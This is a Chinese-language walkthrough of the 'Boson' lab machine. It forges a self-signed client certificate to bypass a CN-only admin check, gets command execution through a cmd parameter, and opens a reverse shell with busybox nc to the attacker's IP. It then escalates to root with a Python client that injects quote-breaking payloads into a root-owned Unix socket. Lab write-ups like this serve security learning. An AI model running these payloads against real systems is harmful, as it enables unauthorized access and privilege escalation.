---
title: Boson
subtitle: 利用客户端证书校验绕过、命令执行与 Unix Socket 注入完成 Boson 靶场
date: 2026-11-29  16:47
tags:
  - 靶机学习
author: 冰冰洁
---
# 信息收集

![[Pasted image 20261126193112.png]]

没有见过`1965`端口。尝试访问报错，于是直接访问80端口看有什么信息，得到以下界面：

![[Pasted image 20261129151437.png]]

概括一下这个网站有以下几个信息：

- **Gemini 服务在 TCP 1965 端口**，需要通过 TLS 连接。
- 连接后发送 `gemini://192.168.56.110:1965/`，服务会返回一段纯文本内容。
- 网页上的 **`/notes`** 是公开的运行日志和运维说明，值得查看。
- 运维接口需要证书；服务以 `boson` 账号运行。
- 页面还提到一个独立的本地 `beam controller` 守护进程，通过 root 拥有的 socket 使用内部二进制协议，而 Gemini 服务只负责报告信息。

于是我们直接去连接这个端口，然后查看他返回的一段纯文本内容：

![[Pasted image 20261129151723.png]]

得到两个接口，一个是日志，另一个是运维

由于网页有提到过日志，于是我先查看日志：得到以下三个链接：

![[Pasted image 20261129151933.png]]

- `/notes/run-041`：Run 041，校准基线
- `/notes/run-042`：Run 042，探测器校准
- `/notes/ops`：运维说明

依次查看：

- **Run 041 – Calibration（校准）**：记录了基线；探测器增益调整到 `0.994`。下一次校准安排在当前 “fill” 结束后。这里的 “fill” 应是实验运行中的一段数据采集周期。
- **Run 042 – Detector Alignment（探测器对准）**：对准状态正常，像素偏差在允许范围内；下一次校准同样在当前采集周期结束后进行。
- **Operations（运维）**：管理访问需要客户端证书，证书主题中的` CN` 必须是 `boson-admin`。运维工具每个班次会签发一张短期证书，服务会在每次管理员请求时检查证书的 `CN`。

发现一个很大的漏洞：**服务端只校验证书主题里的`CN`字段，而非验证整条签发链。这意味着任何人都能自签一张同名证书冒充管理员。**

后台扫描一下：

![[Pasted image 20261129152445.png]]

没有找到有用的路径，尝试手动访问`login`界面失败

# 漏洞利用

## 通过绕过登录管理员账户

既然服务端只验证`cn`字段，那就说明我们可能有办法伪造一个证书，然后以管理员的身份登录

于是我们首先在不提供客户端证书的情况下，与目标建立 TLS 连接，并检查握手过程中服务端是否发送了客户端证书请求：

```bash
echo | timeout 5 openssl s_client -connect 192.168.56.110:1965 -servername boson.lab -state 2>&1 | grep -i "certificate request"
```

![[Pasted image 20261129152849.png]]


服务端确实在握手阶段索要客户端证书。

因此我们需要伪造一个证书，由于这个客户端只检查证书中的`cn`，因此我们可以自己构造一个：

使用以下命令：

```bash
openssl req -x509 -newkey rsa:2048 -nodes -days 1 \  
-keyout boson-admin.key -out boson-admin.crt \  
-subj "/CN=boson-admin" \  
-addext "extendedKeyUsage=clientAuth"
```

|参数|作用|
|---|---|
|`openssl req`|OpenSSL 的证书请求和证书生成命令。|
|`-x509`|直接输出 X.509 证书，而不是只生成证书签名请求（CSR）。这里生成的是自签名证书。|
|`-newkey rsa:2048`|新建一把 2048 位 RSA 私钥，并用它生成证书。|
|`-nodes`|生成**未加密**的私钥文件，不会要求输入私钥保护密码。OpenSSL 3.0 起这个参数已弃用，新版本建议用 `-noenc`。私钥文件需要妥善保管。|
|`-days 1`|设置证书有效期为 1 天。该参数在使用 `-x509` 时生效。|
|`-keyout boson-admin.key`|把新生成的私钥写入 `boson-admin.key`。|
|`-out boson-admin.crt`|把生成的证书写入 `boson-admin.crt`。|
|`-subj "/CN=boson-admin"`|直接设置证书主题为 `CN=boson-admin`，省去交互式填写主题信息。|
|`-addext "extendedKeyUsage=clientAuth"`|在证书中添加扩展用途，标明它用于 TLS 客户端认证。|

```bash
openssl x509 -in boson-admin.crt -noout -subject -nameopt RFC2253
```

验证是否成功

![[Pasted image 20261129153528.png]]

成功

## 验证绕过

由于我们需要确定我们已经绕过成功，这里选择用以下方法确定是否绕过成功：对比法。

通过有证书/无证书两种情况对比来确定我们已经绕过成功：

```bash
printf 'gemini://192.168.56.110:1965/admin\r\n' | \

openssl s_client -connect 192.168.56.110:1965 -quiet 2>/dev/null | head -1

#无证书

printf 'gemini://192.168.56.110:1965/admin\r\n' |
timeout 10 openssl s_client \
  -connect 192.168.56.110:1965 \
  -servername boson.lab \
  -cert boson-admin.crt \
  -key boson-admin.key \
  -state -quiet

#有证书
```

![[Pasted image 20261129154840.png]]


![[Pasted image 20261129154907.png]]

绕过成功，并且成功找到下一步的突破口

## 反弹shell

看到上面的截图，自然会想到参数`cmd`可以传入命令，也就是我们可以反弹shell

首先验证一下是否靶机可以执行参数cmd中的内容：

```bash
printf 'gemini://192.168.56.110:1965/admin/run?cmd=id\r\n' |
timeout 10 openssl s_client \
  -connect 192.168.56.110:1965 \
  -servername boson.lab \
  -cert boson-admin.crt \
  -key boson-admin.key \
  -quiet -ign_eof 2>/dev/null |
tr -d '\r'
```

![[Pasted image 20261129155724.png]]

发现确实可以运行这个内容，于是尝试反弹shell：

```bash
nc -lvnp 6666  #在攻击机上起监听
url="gemini://192.168.56.110:1965/admin/run?cmd=busybox%20nc%20192.168.56.101%206666%20-e%20/bin/bash"

printf '%s\r\n' "$url" |
timeout 10 openssl s_client \
  -connect 192.168.56.110:1965 \
  -servername boson.lab \
  -cert boson-admin.crt \
  -key boson-admin.key \
  -quiet -ign_eof 2>/dev/null |
tr -d '\r'
```

![[Pasted image 20261129160045.png]]

成功，但是这个shell很不稳定，执行一次就退出。于是我们来升级一下：


1. 在反弹回来的 shell 里运行：

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

2. 按 **Ctrl+Z**，暂时挂起本地的 `nc`。

3. 回到 Kali 本地提示符，运行：

```bash
stty raw -echo; fg
```

4. 恢复到反弹 shell 后，再运行：

```bash
export TERM=xterm-256color
```

![[Pasted image 20261129160509.png]]

成功得到稳定shell并拿到用户flag

# root提权

在`opt`下看到一个文件：

![[Pasted image 20261129161419.png]]
![[Pasted image 20261129161435.png]]

协议文档写明 socket 路径是 `/run/boson/beam.sock`、`boson` 组可连接，并称 controller 以 root 运行。

并且在命令那条提到CALIBRATE 把payload 用单引号包裹后拼进 shell 命令。第三条是典型的命令注入前兆——单引号包裹能挡 ; | $ ，却挡不住单引号自身。

于是使用命令查看该文件我们有哪些权限：

![[Pasted image 20261129161713.png]]

开头的 `s` 表示这是 Unix socket；`root boson` 表示所有者是 root、所属组是 `boson`；`rw-rw----`（权限 `0660`）表示 root 和` boson` 组成员可读写。

说明我们可能可以通过这个来得到root权限

## 构造攻击脚本

读取 `/opt/boson/beam-protocol.md` 后，可以确认 root controller 通过本地 Unix socket `/run/boson/beam.sock` 接收 BEAM 请求。当前 `boson` 用户属于 `boson` 组，而该 socket 对 `boson` 组开放读写，因此可以编写客户端直接与 controller 通信。

协议文档说明，`CALIBRATE` 会把目标值传给 `beam-ctl calibrate`。该值被拼进单引号包围的 shell 命令中，因此用 payload `'; id #` 验证单引号是否能逃逸：

- 开头的 `'` 关闭原命令中的单引号；
- `;` 开始执行新的命令；
- `id` 用来确认命令执行身份；
- `#` 注释掉命令后面多余的引号。

如果响应中出现 `uid=0(root)`，就能确认 controller 以 root 身份执行了 payload。之后可以用 `'; cat /root/root.txt; '`：

```bash
python3 - <<'PY'
import socket
import struct

SOCK = "/run/boson/beam.sock"

def xor_bytes(data):
    value = 0
    for byte in data:
        value ^= byte
    return value

def calibrate(payload_text):
    payload = payload_text.encode()
    header = struct.pack(">BBBH", 0x01, 0x03, 1, len(payload))
    frame = b"BEAM" + header + payload + bytes([xor_bytes(header + payload)])

    response = bytearray()
    with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as sock:
        sock.settimeout(8)
        sock.connect(SOCK)
        sock.sendall(frame)

        try:
            while True:
                chunk = sock.recv(4096)
                if not chunk:
                    break
                response.extend(chunk)
        except socket.timeout:
            pass

    if len(response) < 8:
        return f"响应太短：{bytes(response)!r}"

    magic, version, status, length = struct.unpack(">4sBBH", response[:8])
    body = bytes(response[8:8 + length]).decode(errors="replace")
    return f"status={status}\n{body}"

payloads = [
    "'; id #",
    "'; cat /root/root.txt; '",
]

for payload in payloads:
    print(f"\n[CALIBRATE payload] {payload}")
    print(calibrate(payload))
PY
```

成功得到flag：

![[Pasted image 20261129164447.png]]
